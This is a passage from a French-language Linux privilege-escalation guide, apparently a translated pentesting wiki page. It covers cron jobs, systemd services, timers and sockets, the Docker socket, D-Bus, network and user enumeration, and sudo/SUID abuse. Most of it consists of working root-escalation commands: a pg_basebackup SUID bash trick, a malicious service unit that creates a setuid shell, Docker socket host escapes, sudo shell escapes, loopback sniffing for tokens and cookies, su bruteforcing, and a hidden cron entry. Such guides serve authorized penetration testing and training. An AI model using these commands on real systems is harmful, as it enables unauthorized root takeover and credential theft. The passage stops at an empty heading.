Un utilisateur ordinaire capable d’écrire dans le binaire exact exécuté par une tâche cron root peut franchir une frontière de privilèges, mais une vérification de signature personnalisée peut rejeter un remplacement non signé. Dans le cas documenté, l’ELF appartenant à root était en mode `0760`, ce qui permettait à un membre de son groupe de le modifier tandis que le propriétaire root pouvait l’exécuter. Une trace de processus visible montrait `objcopy` extrayant `.text_sig` avant que la tâche n’exécute le binaire ; le script complet du vérificateur n’était pas lisible.<sup>[[2]](#references)</sup>

Le remplacement qui a fonctionné a été signé avec des éléments de signature privés divulgués, à l’aide d’un outil de signature ELF. Sa [documentation du format](https://github.com/NUAA-WatchDog/linux-elf-binary-signer) décrit une section de signature dérivée de la section `.text` de l’exécutable. Il n’est pas démontré que le simple ajout d’un certificat ou d’une chaîne correspondante à `.text_sig` suffise à satisfaire le vérificateur non visible. Vérifiez le chemin réellement planifié, les droits d’écriture effectifs, l’exécution par root et la politique du vérificateur avant de conclure qu’un binaire signé modifiable est exploitable. Une section `.text_sig` à elle seule n’est qu’un indice à examiner.

### <span class="translation-source-anchor" id="frequent-cron-jobs"></span>Tâches cron fréquentes

Vous pouvez surveiller les processus pour repérer ceux qui sont exécutés toutes les 1, 2 ou 5 minutes. Vous pourrez peut-être en tirer parti pour élever vos privilèges.

Par exemple, pour **surveiller toutes les 0,1 s pendant 1 minute**, **trier par nombre de commandes exécutées, de la plus faible à la plus élevée** et supprimer les commandes qui ont été exécutées le plus souvent, vous pouvez faire ceci :

```bash
for i in $(seq 1 610); do ps -e --format cmd >> /tmp/monprocs.tmp; sleep 0.1; done; sort /tmp/monprocs.tmp | uniq -c | grep -v "\[" | sed '/^.\{200\}./d' | sort | grep -E -v "\s*[6-9][0-9][0-9]|\s*[0-9][0-9][0-9][0-9]"; rm /tmp/monprocs.tmp;
```

**Vous pouvez aussi utiliser** [**pspy**](https://github.com/DominicBreuker/pspy/releases) (cet outil surveillera et répertoriera chaque processus qui démarre).

### <span class="translation-source-anchor" id="root-backups-that-preserve-attacker-set-mode-bits-pg_basebackup"></span>Sauvegardes effectuées par root qui préservent les bits de mode définis par l’attaquant (pg_basebackup)

Si une tâche cron appartenant à root exécute `pg_basebackup` (ou toute copie récursive) sur un répertoire de base de données où vous pouvez écrire, vous pouvez déposer un **binaire SUID/SGID** qui sera recopié en tant que **root:root** , avec les mêmes bits de mode, dans le répertoire de sauvegarde.<sup>[[26]](#references)</sup>

Flux de découverte classique (en tant qu’utilisateur de base de données à faibles privilèges) :
- Utilisez `pspy` pour repérer une tâche cron exécutée par root qui appelle quelque chose comme `/usr/lib/postgresql/14/bin/pg_basebackup -h /var/run/postgresql -U postgres -D /opt/backups/current/` toutes les minutes.
- Confirmez que vous pouvez écrire dans le cluster source (par ex. `/var/lib/postgresql/14/main`) et que la destination (`/opt/backups/current`) appartient à root après l’exécution de la tâche.

Exploit:

```bash
# As the DB service user owning the cluster directory
cd /var/lib/postgresql/14/main
cp /bin/bash .
chmod 6777 bash

# Wait for the next root backup run (pg_basebackup preserves permissions)
ls -l /opt/backups/current/bash  # expect -rwsrwsrwx 1 root root ... bash
/opt/backups/current/bash -p    # root shell without dropping privileges
```

Cela fonctionne parce que `pg_basebackup` préserve les bits de mode des fichiers lors de la copie du cluster ; lorsqu’il est exécuté par root, les fichiers de destination héritent de la **propriété root et des bits SUID/SGID choisis par l’attaquant**. Toute routine de sauvegarde ou de copie privilégiée similaire qui conserve les permissions et écrit dans un emplacement exécutable est vulnérable.

### <span class="translation-source-anchor" id="invisible-cron-jobs"></span>Tâches cron invisibles

Il est possible de créer une tâche cron en **plaçant un retour chariot après un commentaire** (sans caractère de nouvelle ligne) ; la tâche cron fonctionnera. Exemple (notez le caractère de retour chariot) :

```bash
#This is a comment inside a cron config file\r* * * * * echo "Surprise!"
```

Pour détecter ce type d’entrée furtive, examinez les fichiers cron avec des outils qui affichent les caractères de contrôle :

```bash
cat -A /etc/crontab
cat -A /etc/cron.d/*
sed -n 'l' /etc/crontab /etc/cron.d/* 2>/dev/null
xxd /etc/crontab | head
```

## Services

### <span class="translation-source-anchor" id="writable-service-files"></span>Fichiers _.service_ accessibles en écriture

Vérifiez si vous pouvez écrire dans un fichier `.service` ; si c’est le cas, vous **pourriez le modifier** afin qu’il **exécute** votre **porte dérobée lorsque le service est** **démarré**, **redémarré** ou **arrêté** (vous devrez peut-être attendre le redémarrage de la machine).\
Par exemple, créez votre porte dérobée dans le fichier .service avec **`ExecStart=/tmp/script.sh`**

### <span class="translation-source-anchor" id="writable-service-binaries"></span>Binaires de service accessibles en écriture

Gardez à l’esprit que si vous avez **des permissions d’écriture sur les binaires exécutés par les services**, vous pouvez les remplacer par des portes dérobées afin que celles-ci s’exécutent lorsque les services sont relancés.

### <span class="translation-source-anchor" id="systemd-path---relative-paths"></span>PATH de systemd - chemins relatifs

Vous pouvez afficher le PATH utilisé par **systemd** avec :

```bash
systemctl show-environment
```

Si vous constatez que vous pouvez **écrire** dans l’un des répertoires du PATH, vous pourrez peut-être **élever vos privilèges**. Recherchez les **chemins relatifs utilisés dans les fichiers de configuration des services** , par exemple :

```bash
ExecStart=faraday-server
ExecStart=/bin/sh -ec 'ifup --allow=hotplug %I; ifquery --state %I'
ExecStop=/bin/sh "uptux-vuln-bin3 -stuff -hello"
```

Créez ensuite un **exécutable** portant le **même nom que le binaire indiqué par le chemin relatif** , dans le répertoire du PATH de systemd où vous pouvez écrire ; lorsque le service doit exécuter l’action vulnérable (**démarrage**, **arrêt**, **rechargement**), votre **porte dérobée sera exécutée** (les utilisateurs sans privilèges ne peuvent généralement pas démarrer ni arrêter les services, mais vérifiez si vous pouvez utiliser `sudo -l`).

**Pour en savoir plus sur les services, consultez `man systemd.service`.**

## <span class="translation-source-anchor" id="timers"></span>**Minuteries**

Les **minuteries** sont des fichiers d’unité systemd dont le nom se termine par `**.timer**` et qui contrôlent des fichiers `**.service**` ou des événements. Les **minuteries** peuvent remplacer cron, car elles prennent en charge les événements temporels calendaires et monotones et peuvent être exécutées de manière asynchrone.

Vous pouvez énumérer tous les minuteurs avec :

```bash
systemctl list-timers --all
```

### <span class="translation-source-anchor" id="writable-timers"></span>Minuteurs accessibles en écriture

Si vous pouvez modifier un minuteur, vous pouvez lui faire exécuter certains éléments de systemd.unit (comme un `.service` ou un `.target`)

```bash
Unit=backdoor.service
```

Dans la documentation, vous pouvez lire ce qui suit à propos de l’unité :

> L’unité à activer à l’expiration de ce minuteur. L’argument est un nom d’unité dont le suffixe n’est pas « .timer ». Si elle n’est pas spécifiée, cette valeur correspond par défaut à un service portant le même nom que l’unité du minuteur, à l’exception du suffixe. (Voir ci-dessus.) Il est recommandé que le nom de l’unité activée et celui de l’unité du minuteur soient identiques, à l’exception du suffixe.

Par conséquent, pour abuser de cette autorisation, vous devez :

- Trouver une unité systemd (comme un `.service`) qui **exécute un binaire accessible en écriture**
- Trouver une unité systemd qui **exécute un chemin relatif** et sur laquelle vous disposez de **privilèges d’écriture** dans le **PATH de systemd** (pour usurper l’identité de cet exécutable)

**Pour en savoir plus sur les minuteurs, consultez `man systemd.timer`.**

### <span class="translation-source-anchor" id="enabling-timer"></span>**Activation du minuteur**

Pour activer un minuteur, vous devez disposer des privilèges root et exécuter :

```bash
sudo systemctl enable backu2.timer
Created symlink /etc/systemd/system/multi-user.target.wants/backu2.timer → /lib/systemd/system/backu2.timer.
```

Notez que le **minuteur** est **activé** en créant un lien symbolique vers celui-ci sur `/etc/systemd/system/<WantedBy_section>.wants/<name>.timer`

## Sockets

Les sockets de domaine Unix (UDS) permettent la **communication entre processus** sur une même machine ou sur des machines différentes, dans le cadre de modèles client-serveur. Ils utilisent des fichiers descripteurs Unix standard pour la communication entre ordinateurs et sont configurés au moyen de fichiers `.socket`.<sup>[[14]](#references)</sup>

Les sockets peuvent être configurés à l’aide de fichiers `.socket`.

**Pour en savoir plus sur les sockets, consultez `man systemd.socket`.** Dans ce fichier, plusieurs paramètres intéressants peuvent être configurés :

- `ListenStream`, `ListenDatagram`, `ListenSequentialPacket`, `ListenFIFO`, `ListenSpecial`, `ListenNetlink`, `ListenMessageQueue`, `ListenUSBFunction`: Ces options sont différentes, mais elles servent toutes à **indiquer où le socket sera à l’écoute** (le chemin du fichier socket AF_UNIX, l’adresse IPv4/6 et/ou le numéro de port à écouter, etc.)
- `Accept` : accepte un argument booléen. Si **true**, une **instance de service est lancée pour chaque connexion entrante** et seul le socket de connexion lui est transmis. Si **false**, tous les sockets en écoute sont **transmis à l’unité de service démarrée**, et une seule unité de service est lancée pour toutes les connexions. Cette valeur est ignorée pour les sockets de datagrammes et les FIFOs, où une seule unité de service traite systématiquement tout le trafic entrant. **La valeur par défaut est false**. Pour des raisons de performance, il est recommandé de n’écrire de nouveaux démons que d’une manière compatible avec `Accept=no`.
- `ExecStartPre`, `ExecStartPost` : acceptent une ou plusieurs lignes de commande, qui sont **exécutées avant** ou **après** la **création** et la liaison des **sockets** /FIFOs en écoute, respectivement. Le premier élément de la ligne de commande doit être un nom de fichier absolu, suivi des arguments du processus.
- `ExecStopPre`, `ExecStopPost` : commandes **supplémentaires** **exécutées avant** ou **après** la fermeture des **sockets**/FIFO sont **fermés** et supprimés, respectivement.
- `Service` : indique le nom de l’unité **de service** **à activer** lors de la réception de **trafic entrant**. Ce paramètre n’est autorisé que pour les sockets avec Accept=no. Par défaut, il s’agit du service portant le même nom que le socket (avec le suffixe remplacé). Dans la plupart des cas, cette option ne devrait pas être nécessaire.

### <span class="translation-source-anchor" id="writable-socket-files"></span>Fichiers .socket accessibles en écriture

Si vous trouvez un fichier `.socket` **accessible en écriture** , vous pouvez **ajouter** au début de la section `[Socket]` une ligne telle que : `ExecStartPre=/home/kali/sys/backdoor` ; la porte dérobée sera alors exécutée avant la création du socket. Par conséquent, vous devrez **probablement attendre le redémarrage de la machine.**\
_Notez que le système doit utiliser la configuration de ce fichier socket, sinon la porte dérobée ne sera pas exécutée._

### <span class="translation-source-anchor" id="socket-activation--writable-unit-path-create-missing-service"></span>Activation par socket + chemin d’unité accessible en écriture (création du service manquant)

Une autre erreur de configuration à fort impact est la suivante :

- une unité socket avec `Accept=no` et `Service=<name>.service`
- l’unité de service référencée est absente
- un attaquant peut écrire dans `/etc/systemd/system` (ou un autre chemin de recherche des unités)

Dans ce cas, l’attaquant peut en créer une `<name>.service`, puis envoyer du trafic au socket pour que systemd charge et exécute le nouveau service en tant que root.

Déroulement rapide :

```bash
systemctl cat vuln.socket
# [Socket]
# Accept=no
# Service=vuln.service
```

```bash
cat >/etc/systemd/system/vuln.service <<'EOF'
[Service]
Type=oneshot
ExecStart=/bin/bash -c 'cp /bin/bash /var/tmp/rootbash && chmod 4755 /var/tmp/rootbash'
EOF
nc -q0 127.0.0.1 9999
/var/tmp/rootbash -p
```

### <span class="translation-source-anchor" id="writable-sockets"></span>Sockets accessibles en écriture

Si vous **identifiez un socket accessible en écriture** (_nous parlons ici de sockets Unix, et non des fichiers de configuration `.socket`_), vous pouvez **communiquer** avec ce socket et peut-être exploiter une vulnérabilité.

### <span class="translation-source-anchor" id="enumerate-unix-sockets"></span>Énumérer les sockets Unix

```bash
netstat -a -p --unix
```

### <span class="translation-source-anchor" id="raw-connection"></span>Connexion brute

```bash
#apt-get install netcat-openbsd
nc -U /tmp/socket  #Connect to UNIX-domain stream socket
nc -uU /tmp/socket #Connect to UNIX-domain datagram socket

#apt-get install socat
socat - UNIX-CLIENT:/dev/socket #connect to UNIX-domain socket, irrespective of its type
```

**Exemple d’exploitation :**


{{#ref}}
../../network-information/socket-command-injection.md
{{#endref}}

### <span class="translation-source-anchor" id="http-sockets"></span>Sockets HTTP

Notez qu’il peut y avoir des **sockets à l’écoute de requêtes HTTP** (_je ne parle pas des fichiers .socket, mais des fichiers faisant office de sockets Unix_). Vous pouvez vérifier cela avec :

```bash
curl --max-time 2 --unix-socket /path/to/socket/file http://localhost/
```

Si le socket **répond à une requête HTTP** , vous pouvez alors **communiquer** avec lui et peut-être **exploiter une vulnérabilité**.

### <span class="translation-source-anchor" id="writable-docker-socket"></span>Socket Docker accessible en écriture

Le socket Docker, souvent situé à `/var/run/docker.sock`, est un fichier critique qui doit être sécurisé. Par défaut, l’utilisateur `root` et les membres du groupe `docker` disposent d’un accès en écriture. Un accès en écriture à cette socket peut entraîner une élévation de privilèges. Voici comment procéder, ainsi que d’autres méthodes si l’interface en ligne de commande Docker n’est pas disponible.

#### <span class="translation-source-anchor" id="privilege-escalation-with-docker-cli"></span>**Élévation de privilèges avec l’interface en ligne de commande Docker**

Si vous disposez d’un accès en écriture à la socket Docker, vous pouvez élever vos privilèges à l’aide des commandes suivantes :<sup>[[15]](#references)</sup>

```bash
docker -H unix:///var/run/docker.sock run -v /:/host -it ubuntu chroot /host /bin/bash
docker -H unix:///var/run/docker.sock run -it --privileged --pid=host debian nsenter -t 1 -m -u -n -i sh
```

Ces commandes permettent d’exécuter un conteneur avec un accès de niveau root au système de fichiers de l’hôte.

#### <span class="translation-source-anchor" id="using-docker-api-directly"></span>**Utilisation directe de l’API Docker**

Lorsque l’interface en ligne de commande Docker n’est pas disponible, il est tout de même possible d’exploiter la socket Docker en envoyant des requêtes HTTP brutes via la socket Unix. La méthode la plus fiable consiste à :

- créer un conteneur auxiliaire à longue durée de vie avec le répertoire racine de l’hôte monté en liaison
- le démarrer
- créer une instance `exec` dans ce conteneur auxiliaire
- démarrer l’instance `exec` et récupérer la sortie via l’API

**Lister les images Docker**

```bash
curl --unix-socket /var/run/docker.sock http://localhost/images/json
```

**Créer et démarrer un conteneur auxiliaire**

```bash
HELPER=helper

curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Image":"alpine:3.20","Cmd":["sleep","99999"],"HostConfig":{"Binds":["/:/host"]}}' \
  "http://localhost/v1.47/containers/create?name=${HELPER}"

curl --unix-socket /var/run/docker.sock \
  -X POST "http://localhost/v1.47/containers/${HELPER}/start"
```

**Créer une instance exec**

```bash
EXEC_ID=$(
  curl -s --unix-socket /var/run/docker.sock \
    -H "Content-Type: application/json" \
    -d '{"AttachStdout":true,"AttachStderr":true,"Tty":true,"Cmd":["sh","-lc","find /host/root -maxdepth 1 -type f"]}' \
    "http://localhost/v1.47/containers/${HELPER}/exec" \
  | tr -d '\n' \
  | sed -n 's/.*"Id":"\([^"]*\)".*/\1/p'
)
```

**Démarrer l’instance exec et récupérer la sortie**

```bash
curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Detach":false,"Tty":true}' \
  "http://localhost/v1.47/exec/${EXEC_ID}/start"
```

Cette méthode est généralement plus fiable que d’essayer de piloter `attach` manuellement avec `socat` ou `nc -U`. Une fois que vous pouvez créer un conteneur auxiliaire avec `/:/host`, vous pouvez utiliser d’autres instances `exec` pour lire des fichiers comme `/host/root/...`, ajouter des clés SSH dans `/host/root/.ssh` ou modifier les fichiers de démarrage de l’hôte.

### <span class="translation-source-anchor" id="others"></span>Autres

Notez que si vous disposez de droits d’écriture sur la socket Docker parce que vous êtes **membre du groupe `docker`** , vous avez [**davantage de moyens d’élever vos privilèges**](../../user-information/interesting-groups-linux-pe/index.html#docker-group). Si [**l’API Docker écoute sur un port, vous pouvez également la compromettre** ](../../../network-services-pentesting/2375-pentesting-docker.md#compromising).

Consultez **d’autres méthodes pour sortir des conteneurs ou exploiter les environnements d’exécution de conteneurs afin d’élever vos privilèges** dans :


{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

## <span class="translation-source-anchor" id="containerd-ctr-privilege-escalation"></span>Élévation de privilèges avec Containerd (ctr)

Si vous constatez que vous pouvez utiliser la commande **`ctr`** , consultez la page suivante, car **vous pourriez l’exploiter pour élever vos privilèges** :


{{#ref}}
../../containers-namespaces/containerd-ctr-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="runc-privilege-escalation"></span>Élévation de privilèges avec **RunC**

Si vous constatez que vous pouvez utiliser la commande **`runc`** , consultez la page suivante, car **vous pourriez en abuser pour élever vos privilèges** :


{{#ref}}
../../containers-namespaces/runc-privilege-escalation.md
{{#endref}}

## **D-Bus**

D-Bus est un système sophistiqué de **communication interprocessus (IPC)** qui permet aux applications d’interagir efficacement et de partager des données. Conçu pour les systèmes Linux modernes, il offre un cadre robuste pour différentes formes de communication entre applications.<sup>[[16]](#references)</sup>

Le système est polyvalent et prend en charge les mécanismes IPC de base qui facilitent les échanges de données entre processus, à la manière de **sockets de domaine UNIX améliorées**. Il permet également de diffuser des événements ou des signaux, favorisant ainsi une intégration fluide entre les composants du système. Par exemple, un signal émis par un démon Bluetooth pour annoncer un appel entrant peut inciter un lecteur de musique à couper le son, améliorant ainsi l’expérience utilisateur. En outre, D-Bus prend en charge un système d’objets distants qui simplifie les demandes de service et les appels de méthodes entre applications, rationalisant ainsi des processus traditionnellement complexes.

D-Bus fonctionne selon un **modèle d’autorisation/refus** qui gère les autorisations des messages (appels de méthodes, émissions de signaux, etc.) en fonction de l’effet cumulatif des règles de stratégie correspondantes. Ces stratégies définissent les interactions avec le bus et peuvent permettre une élévation de privilèges par l’exploitation de ces autorisations.

Un exemple de stratégie dans `/etc/dbus-1/system.d/wpa_supplicant.conf` est présenté ; il détaille les autorisations permettant à l’utilisateur root de posséder `fi.w1.wpa_supplicant1`, de lui envoyer des messages et d’en recevoir.

Les stratégies qui ne précisent aucun utilisateur ni groupe s’appliquent à tous, tandis que les stratégies du contexte « par défaut » s’appliquent à tous les cas non couverts par d’autres stratégies spécifiques.

```xml
<policy user="root">
    <allow own="fi.w1.wpa_supplicant1"/>
    <allow send_destination="fi.w1.wpa_supplicant1"/>
    <allow send_interface="fi.w1.wpa_supplicant1"/>
    <allow receive_sender="fi.w1.wpa_supplicant1" receive_type="signal"/>
</policy>
```

**Découvrez ici comment énumérer les communications D-Bus et les exploiter :**


{{#ref}}
../../processes-crontab-systemd-dbus/d-bus-enumeration-and-command-injection-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="network"></span>**Réseau**

Il est toujours intéressant d’énumérer le réseau et de déterminer la position de la machine.

### <span class="translation-source-anchor" id="generic-enumeration"></span>Énumération générale

```bash
#Hostname, hosts and DNS
cat /etc/hostname /etc/hosts /etc/resolv.conf
dnsdomainname

#NSS resolution order (hosts file vs DNS)
grep -E '^(hosts|networks):' /etc/nsswitch.conf
getent hosts localhost

#Content of /etc/inetd.conf & /etc/xinetd.conf
cat /etc/inetd.conf /etc/xinetd.conf

#Interfaces
cat /etc/networks
(ifconfig || ip a)
(ip -br addr || ip addr show)

#Routes and policy routing (pivot paths)
ip route
ip -6 route
ip rule
ip route get 1.1.1.1

#L2 neighbours
(arp -e || arp -a || ip neigh)

#Neighbours
(arp -e || arp -a)
(route || ip n)

#L2 topology (VLANs/bridges/bonds)
ip -d link
bridge link 2>/dev/null

#Network namespaces (hidden interfaces/routes in containers)
ip netns list 2>/dev/null
ls /var/run/netns/ 2>/dev/null
nsenter --net=/proc/1/ns/net ip a 2>/dev/null

#Iptables rules
(timeout 1 iptables -L 2>/dev/null; cat /etc/iptables/* | grep -v "^#" | grep -Pv "\W*\#" 2>/dev/null)

#nftables and firewall wrappers (modern hosts)
sudo nft list ruleset 2>/dev/null
sudo nft list ruleset -a 2>/dev/null
sudo ufw status verbose 2>/dev/null
sudo firewall-cmd --state 2>/dev/null
sudo firewall-cmd --list-all 2>/dev/null

#Forwarding / asymmetric routing / conntrack state
sysctl net.ipv4.ip_forward net.ipv6.conf.all.forwarding net.ipv4.conf.all.rp_filter 2>/dev/null
sudo conntrack -L 2>/dev/null | head -n 20

#Files used by network services
lsof -i
```

Si une entrée active dans `/etc/inetd.conf` lance GNU Inetutils `telnetd` en tant que root, vérifiez la version du binaire configuré et le service en écoute localement, même si le port est lié uniquement à l’interface loopback. Les versions de GNU Inetutils comprises entre 1.9.3 et 2.7 comportaient un [contournement de l’authentification Telnet](https://seclists.org/oss-sec/2026/q1/89) par lequel la valeur `USER` fournie par le client était transmise à `login -f` (CVE-2026-24061). Un processus ou une chaîne de version constitue un indice ; vérifiez l’état des correctifs du fournisseur et le démon réellement utilisé avant de considérer le système comme exposé. Le [guide Telnet](../../../network-services-pentesting/pentesting-telnet.md) fournit davantage de détails.

### <span class="translation-source-anchor" id="outbound-filtering-quick-triage"></span>Triage rapide du filtrage sortant

Si l’hôte peut exécuter des commandes, mais que les connexions de rappel échouent, distinguez rapidement le filtrage DNS, du transport, du proxy et des routes :

```bash
# DNS over UDP and TCP (TCP fallback often survives UDP/53 filters)
dig +time=2 +tries=1 @1.1.1.1 google.com A
dig +tcp +time=2 +tries=1 @1.1.1.1 google.com A

# Common outbound ports
for p in 22 25 53 80 443 587 8080 8443; do nc -vz -w3 example.org "$p"; done

# Route/path clue for 443 filtering
sudo traceroute -T -p 443 example.org 2>/dev/null || true

# Proxy-enforced environments and remote-DNS SOCKS testing
env | grep -iE '^(http|https|ftp|all)_proxy|no_proxy'
curl --socks5-hostname <ip>:1080 https://ifconfig.me
```

### <span class="translation-source-anchor" id="open-ports"></span>Ports ouverts

Vérifiez toujours les services réseau exécutés sur la machine avec lesquels vous n’avez pas pu interagir avant d’y accéder :

```bash
(netstat -punta || ss --ntpu)
(netstat -punta || ss --ntpu) | grep "127.0"
ss -tulpn
#Quick view of local bind addresses (great for hidden/isolated interfaces)
ss -tulpn | awk '{print $5}' | sort -u
```

Classez les services en écoute selon l’adresse de liaison :

- `0.0.0.0` / `[::]` : exposé sur toutes les interfaces locales.
- `127.0.0.1` / `::1` : accessibles uniquement en local (bons candidats pour un tunnel/transfert).
- Adresses IP internes spécifiques (p. ex. `10.x`, `172.16/12`, `192.168.x`, `fe80::`) : généralement accessibles uniquement depuis des segments internes.

### <span class="translation-source-anchor" id="local-only-service-triage-workflow"></span>Procédure de triage des services accessibles uniquement en local

Lorsque vous compromettez un hôte, les services liés à `127.0.0.1` deviennent souvent accessibles pour la première fois depuis votre shell. Voici une procédure locale rapide :

```bash
# 1) Find local listeners
ss -tulnp

# 2) Discover open localhost TCP ports
nmap -Pn --open -p- 127.0.0.1

# 3) Fingerprint only discovered ports
nmap -Pn -sV -p <ports> 127.0.0.1

# 4) Manually interact / banner grab
nc 127.0.0.1 <port>
printf 'HELP\r\n' | nc 127.0.0.1 <port>
```

### <span class="translation-source-anchor" id="linpeas-as-a-network-scanner-network-only-mode"></span>LinPEAS comme scanner réseau (mode réseau uniquement)

En plus des vérifications PE locales, linPEAS peut fonctionner comme un scanner réseau ciblé. Il utilise les binaires disponibles dans `$PATH` (généralement `fping`, `ping`, `nc`, `ncat`) et n’installe aucun outil.

```bash
# Auto-discover subnets + hosts + quick ports
./linpeas.sh -t

# Host discovery in CIDR
./linpeas.sh -d 10.10.10.0/24

# Host discovery + custom ports
./linpeas.sh -d 10.10.10.0/24 -p 22,80,443

# Scan one IP (default/common ports)
./linpeas.sh -i 10.10.10.20

# Scan one IP with selected ports
./linpeas.sh -i 10.10.10.20 -p 21,22,80,443
```

Si vous passez `-d`, `-p` ou `-i` sans `-t`, linPEAS fonctionne comme un pur scanner réseau (en ignorant le reste des vérifications d’élévation de privilèges).

### <span class="translation-source-anchor" id="sniffing"></span>Capture de trafic

Vérifiez si vous pouvez intercepter le trafic. Si c’est le cas, vous pourrez peut-être récupérer des identifiants.

```
timeout 1 tcpdump
```

Vérifications pratiques rapides :

```bash
#Can I capture without full sudo?
which dumpcap && getcap "$(which dumpcap)"

#Find capture interfaces
tcpdump -D
ip -br addr
```

L’interface de bouclage (`lo`) est particulièrement utile après une compromission, car de nombreux services internes exposent des jetons/cookies/identifiants sur cette interface :

```bash
sudo tcpdump -i lo -s 0 -A -n 'tcp port 80 or 8000 or 8080' \
  | egrep -i 'authorization:|cookie:|set-cookie:|x-api-key|bearer|token|csrf'
```

Capturez maintenant, analysez plus tard :

```bash
sudo tcpdump -i any -s 0 -n -w /tmp/capture.pcap
tshark -r /tmp/capture.pcap -Y http.request \
  -T fields -e frame.time -e ip.src -e http.host -e http.request.uri
```

## <span class="translation-source-anchor" id="users"></span>Utilisateurs

### <span class="translation-source-anchor" id="generic-enumeration-1"></span>Énumération générale

Vérifiez **qui** vous êtes, de quels **privilèges** vous disposez, quels **utilisateurs** figurent sur le système, lesquels peuvent se **connecter** et lesquels ont les **privilèges root :**

```bash
#Info about me
id || (whoami && groups) 2>/dev/null
#List all users
cat /etc/passwd | cut -d: -f1
#List users with console
cat /etc/passwd | grep "sh$"
#List superusers
awk -F: '($3 == "0") {print}' /etc/passwd
#Currently logged users
who
w
#Only usernames
users
#Login history
last | tail
#Last log of each user
lastlog2 2>/dev/null || lastlog

#List all users and their groups
for i in $(cut -d":" -f1 /etc/passwd 2>/dev/null);do id $i;done 2>/dev/null | sort
#Current user PGP keys
gpg --list-keys 2>/dev/null
```

### <span class="translation-source-anchor" id="big-uid"></span>UID élevé

Certaines versions de Linux étaient affectées par un bogue permettant aux utilisateurs ayant un **UID > INT_MAX** d’élever leurs privilèges. Plus d’informations : [ici](https://gitlab.freedesktop.org/polkit/polkit/issues/74), [ici](https://github.com/mirchr/security-research/blob/master/vulnerabilities/CVE-2018-19788.sh) et [ici](https://twitter.com/paragonsec/status/1071152249529884674).<sup>[[33]](#references)[[34]](#references)[[35]](#references)</sup>\
**Exploitez-le** avec : **`systemd-run -t /bin/bash`**

### <span class="translation-source-anchor" id="groups"></span>Groupes

Vérifiez si vous êtes **membre d’un groupe** susceptible de vous accorder des privilèges root :


{{#ref}}
../../user-information/interesting-groups-linux-pe/
{{#endref}}

### <span class="translation-source-anchor" id="clipboard"></span>Presse-papiers

Vérifiez si le presse-papiers contient quelque chose d’intéressant (si possible)

```bash
if [ `which xclip 2>/dev/null` ]; then
    echo "Clipboard: "`xclip -o -selection clipboard 2>/dev/null`
    echo "Highlighted text: "`xclip -o 2>/dev/null`
  elif [ `which xsel 2>/dev/null` ]; then
    echo "Clipboard: "`xsel -ob 2>/dev/null`
    echo "Highlighted text: "`xsel -o 2>/dev/null`
  else echo "Not found xsel and xclip"
  fi
```

### <span class="translation-source-anchor" id="password-policy"></span>Stratégie de mot de passe

```bash
grep "^PASS_MAX_DAYS\|^PASS_MIN_DAYS\|^PASS_WARN_AGE\|^ENCRYPT_METHOD" /etc/login.defs
```

### <span class="translation-source-anchor" id="known-passwords"></span>Mots de passe connus

Si vous **connaissez un mot de passe** de l’environnement, **essayez de vous connecter avec chaque utilisateur** en utilisant ce mot de passe.

### <span class="translation-source-anchor" id="su-brute"></span>Bruteforce avec su

Si le bruit ne vous dérange pas et que les binaires `su` et `timeout` sont présents sur l’ordinateur, vous pouvez tenter de forcer le mot de passe d’un utilisateur à l’aide de [su-bruteforce](https://github.com/carlospolop/su-bruteforce).\
[**Linpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) essaie également de forcer les mots de passe des utilisateurs avec le paramètre `-a`.

## <span class="translation-source-anchor" id="writable-path-abuses"></span>Abus des chemins PATH accessibles en écriture

### <span class="translation-source-anchor" id="path-1"></span>$PATH

Si vous découvrez que vous pouvez **écrire dans un dossier du $PATH** , vous pouvez peut-être élever vos privilèges en **créant une porte dérobée dans le dossier accessible en écriture** , portant le nom d’une commande qui sera exécutée par un autre utilisateur (idéalement root) et qui **n’est pas chargée depuis un dossier situé avant** votre dossier accessible en écriture dans le $PATH.

### <span class="translation-source-anchor" id="sudo-and-suid"></span>SUDO et SUID

Vous pouvez être autorisé à exécuter certaines commandes avec sudo, ou celles-ci peuvent avoir le bit SUID. Vérifiez avec :

```bash
sudo -l #Check commands you can execute with sudo
find / -perm -4000 2>/dev/null #Find all SUID binaries
```

Certaines **commandes inattendues permettent de lire et/ou d’écrire des fichiers, voire d’exécuter une commande**.<sup>[[8]](#references)</sup> Par exemple :

```bash
sudo awk 'BEGIN {system("/bin/sh")}'
sudo find /etc -exec sh -i \;
sudo tcpdump -n -i lo -G1 -w /dev/null -z ./runme.sh
sudo tar c a.tar -I ./runme.sh a
ftp>!/bin/sh
less>! <shell_comand>
```

### NOPASSWD

La configuration de sudo peut autoriser un utilisateur à exécuter certaines commandes avec les privilèges d’un autre utilisateur sans connaître son mot de passe.

```
$ sudo -l
User demo may run the following commands on crashlab:
    (root) NOPASSWD: /usr/bin/vim
```

Dans cet exemple, l’utilisateur `demo` peut exécuter `vim` en tant que `root`. Il est alors facile d’obtenir un shell en ajoutant une clé SSH au répertoire root ou en appelant `sh`.

```
sudo vim -c '!sh'
```

### <span class="translation-source-anchor" id="unquoted-bash-comparison-in-a-sudo-script"></span>Comparaison Bash sans guillemets dans un script sudo

Dans Bash, le membre de droite de `[[ "$protected" == $candidate ]]` est un motif. Si un script sudo pouvant être exécuté en tant que root renseigne `candidate` à partir d’un fichier contrôlé par l’appelant, une valeur telle que `prefix*` peut correspondre au début d’une chaîne protégée. Des chemins de réussite et d’erreur différents peuvent alors révéler un oracle de préfixe. Mettez le membre de droite entre guillemets (`[[ "$protected" == "$candidate" ]]`) lorsque vous souhaitez une égalité littérale. Avant de considérer une comparaison sans guillemets comme exploitable, vérifiez les arguments sudo réels, la provenance de l’entrée et le comportement observable des branches. Le [manuel GNU Bash](https://www.gnu.org/software/bash/manual/html_node/Conditional-Constructs.html) définit ce comportement des motifs.

### <span class="translation-source-anchor" id="prusaslicer-project-files-under-sudo"></span>Fichiers de projet PrusaSlicer exécutés avec sudo

